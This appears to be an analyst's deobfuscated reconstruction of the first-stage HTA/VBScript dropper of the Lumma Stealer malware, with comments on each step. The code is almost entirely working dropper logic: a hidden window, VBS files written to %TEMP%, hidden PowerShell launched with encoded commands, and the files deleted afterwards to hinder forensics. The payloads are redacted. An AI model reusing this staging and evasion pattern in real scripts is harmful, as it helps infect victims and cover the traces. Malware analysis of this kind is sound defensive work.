' ============================================================================
'  LUMMA STEALER DROPPER - DEOBFUSCATED STAGE 1 (HTA / VBS logic)
'
'  Reconstructed readable version of what the HTA's Window_OnLoad does.
'  The original HTA:
'    - hides itself (resizeTo 0,0 / moveTo -30000,-30000, no taskbar icon)
'    - body contains only:  <!-- Error 404 -->
'    - holds 3 encoded blobs but only executes indices 0 and 1
'    - deletes the VBS files after 120 s and closes (anti-forensics)
' ============================================================================

Dim encodedCmds(2)
' Base64 UTF-16LE PowerShell payloads (see deobfuscated_payload.ps1):
encodedCmds(0) = "<BLOB 0: powershell -EncodedCommand payload>"
encodedCmds(1) = "<BLOB 1: identical logic, different var names>"
encodedCmds(2) = "<BLOB 2: identical logic, different var names - UNUSED (loop stops at 1)>"

Dim fileNames(2)
fileNames(0) = "wywd7WDgD_hnw5VYbd.vbs"
fileNames(1) = "oxSTD4wj7ZktV8.vbs"
fileNames(2) = "uXWP2n7yjHoVrhjwvbJl.vbs"   ' unused - never written by the loop

Dim fso, wsh, tempFolder, i, filePath, dropperContent
Set fso = CreateObject("Scripting.FileSystemObject")
Set wsh = CreateObject("WScript.Shell")
tempFolder = fso.GetSpecialFolder(2)        ' %TEMP%

' ----------------------------------------------------------------------------
' Runs TWICE (For i = 0 To 1). For each iteration it writes a VBS dropper
' to %TEMP% and executes it hidden. The only real difference between the
' two iterations is the encoded blob they launch.
' ----------------------------------------------------------------------------
For i = 0 To 1
    filePath = tempFolder & "\" & fileNames(i)

    ' --- content of each VBS dropper file ---
    ' NOTE: the "randomTitle" block is DEAD CODE. It picks a fake process
    ' name ("System Process" / "Windows Update" / "Runtime Broker") but the
    ' variable is never used afterwards - leftover from a builder template
    ' that normally shows a fake MsgBox.
    dropperContent = _
        "On Error Resume Next" & vbCrLf & _
        "Randomize" & vbCrLf & _
        "Dim titles, randomTitle" & vbCrLf & _
        "titles = Array(""System Process"", ""Windows Update"", ""Runtime Broker"")" & vbCrLf & _
        "randomTitle = titles(Int((UBound(titles) + 1) * Rnd))" & vbCrLf & _
        "Dim encoded" & vbCrLf & _
        "encoded = """ & encodedCmds(i) & """" & vbCrLf & _
        "Set sh = CreateObject(""WScript.Shell"")" & vbCrLf & _
        "sh.Run ""powershell.exe -W Hidden -EncodedCommand "" & encoded, 0, False"
        '                                  ^^^^^^^^^^^^^^^^^ ^  ^  ^^^^^
        '                                  hidden window     0  False = do not wait

    ' --- write the dropper to %TEMP% ---
    Set file = fso.CreateTextFile(filePath, True)
    file.Write dropperContent
    file.Close

    ' --- run it silently: window style 0 = hidden ---
    wsh.Run "wscript.exe """ & filePath & """", 0, False
Next

' ----------------------------------------------------------------------------
' Anti-forensics: 120 seconds after execution, delete both VBS droppers and
' close the HTA window (which the victim never saw anyway).
' ----------------------------------------------------------------------------
window.setTimeout "CleanUp", 120000, "VBScript"

Sub CleanUp()
    On Error Resume Next
    Dim fso, i, filePath
    Set fso = CreateObject("Scripting.FileSystemObject")
    tempFolder = fso.GetSpecialFolder(2)
    For i = 0 To 1
        filePath = tempFolder & "\" & fileNames(i)
        fso.DeleteFile filePath
    Next
    window.close
End Sub
